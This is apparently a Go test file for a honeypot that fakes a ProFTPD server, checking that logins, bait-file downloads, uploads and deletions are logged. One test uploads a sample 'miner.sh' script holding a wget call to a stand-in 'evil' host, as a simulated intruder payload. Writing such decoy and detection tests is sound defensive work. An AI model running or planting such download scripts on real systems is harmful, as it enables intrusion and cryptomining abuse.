package main

import (
	"bufio"
	"net"
	"strconv"
	"strings"
	"testing"
	"time"
)

// ftpClient is a real TCP client for the fake ProFTPD (PASV needs a real
// data connection, so no net.Pipe here).
type ftpClient struct {
	t  *testing.T
	c  net.Conn
	r  *bufio.Reader
	ip string
}

func dialFTP(t *testing.T) *ftpClient {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	go ftpServe(ln)
	c, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	f := &ftpClient{t: t, c: c, r: bufio.NewReader(c)}
	f.ip, _, _ = net.SplitHostPort(c.LocalAddr().String())
	f.reply() // 220 banner
	return f
}

// reply reads one reply line, or the last line of a multi-line reply.
func (f *ftpClient) reply() string {
	f.c.SetReadDeadline(time.Now().Add(5 * time.Second))
	var l string
	for {
		s, err := f.r.ReadString('\n')
		if err != nil {
			f.t.Fatalf("read: %v", err)
		}
		l = s
		if len(s) < 4 || s[3] != '-' { // "250-x" continues, "250 x" ends
			break
		}
	}
	return strings.TrimRight(l, "\r\n")
}

// cmd sends a command and returns the last reply line; an empty line just
// reads a pending reply (e.g. the 226 after a data transfer).
func (f *ftpClient) cmd(line, wantPrefix string) string {
	f.t.Helper()
	if line != "" {
		f.c.SetWriteDeadline(time.Now().Add(5 * time.Second))
		if _, err := f.c.Write([]byte(line + "\r\n")); err != nil {
			f.t.Fatal(err)
		}
	}
	r := f.reply()
	if wantPrefix != "" && !strings.HasPrefix(r, wantPrefix) {
		f.t.Fatalf("cmd %q: want %q, got %q", line, wantPrefix, r)
	}
	return r
}

// pasv issues PASV and dials the data port the server announced.
func (f *ftpClient) pasv() net.Conn {
	f.t.Helper()
	r := f.cmd("PASV", "227")
	m := strings.Split(r, "(")[1]
	m = strings.TrimRight(m, ")")
	parts := strings.Split(m, ",")
	if len(parts) != 6 {
		f.t.Fatalf("bad PASV reply %q", r)
	}
	p1, _ := strconv.Atoi(parts[4])
	p2, _ := strconv.Atoi(parts[5])
	d, err := net.Dial("tcp", net.JoinHostPort(strings.Join(parts[:4], "."), strconv.Itoa(p1*256+p2)))
	if err != nil {
		f.t.Fatal(err)
	}
	return d
}

func TestFTPLoginAndList(t *testing.T) {
	logs := captureLog(t)
	f := dialFTP(t)
	f.cmd("USER backup", "331")
	f.cmd("PASS hunter2", "230")
	f.cmd("SYST", "215")
	f.cmd("PWD", "257")
	f.cmd("TYPE I", "200")
	d := f.pasv()
	f.cmd("LIST", "150")
	out, _ := bufio.NewReader(d).ReadString(0)
	_ = out
	d.Close()
	f.cmd("", "226")
	f.cmd("QUIT", "221")
	l := logs()
	for _, want := range []string{`"trap":"ftp"`, `"action":"login"`, "backup / hunter2 (try 1)"} {
		if !strings.Contains(l, want) {
			t.Fatalf("log missing %q in\n%s", want, l)
		}
	}
}

func TestFTPRetrBait(t *testing.T) {
	logs := captureLog(t)
	f := dialFTP(t)
	f.cmd("USER u", "331")
	f.cmd("PASS p", "230")
	d := f.pasv()
	f.cmd("RETR /backups/prod-secrets.json", "150")
	b := make([]byte, 4096)
	n, _ := d.Read(b)
	d.Close()
	f.cmd("", "226")
	if !strings.Contains(string(b[:n]), "Spr1ngtime!2024") {
		t.Fatalf("bait file content wrong: %q", b[:n])
	}
	f.cmd("RETR /nope.sh", "550")
	l := logs()
	if !strings.Contains(l, `"action":"get"`) || !strings.Contains(l, "prod-secrets.json") {
		t.Fatalf("RETR not logged:\n%s", l)
	}
}

func TestFTPStorIsADrop(t *testing.T) {
	logs := captureLog(t)
	f := dialFTP(t)
	f.cmd("USER u", "331")
	f.cmd("PASS p", "230")
	d := f.pasv()
	f.cmd("STOR miner.sh", "150")
	d.Write([]byte("#!/bin/sh\nwget http://evil/x\n"))
	d.Close()
	f.cmd("", "226")
	l := logs()
	if !strings.Contains(l, `"action":"put"`) || !strings.Contains(l, "miner.sh") {
		t.Fatalf("STOR not logged:\n%s", l)
	}
	f.cmd("DELE /www/index.html", "250")
	if !strings.Contains(logs(), `"action":"del"`) {
		t.Fatalf("DELE not logged:\n%s", logs())
	}
}

// The Plesk firewall only lets passive data ports 49152-65535 through, while the
// kernel's ephemeral range starts at 32768: pick the data port in the open range.
func TestFTPPassivePortInFirewallRange(t *testing.T) {
	for i := 0; i < 50; i++ {
		d, err := pasvListen()
		if err != nil {
			t.Fatal(err)
		}
		p := d.Addr().(*net.TCPAddr).Port
		d.Close()
		if p < pasvMin || p > pasvMax {
			t.Fatalf("passive port %d outside %d-%d", p, pasvMin, pasvMax)
		}
	}
}
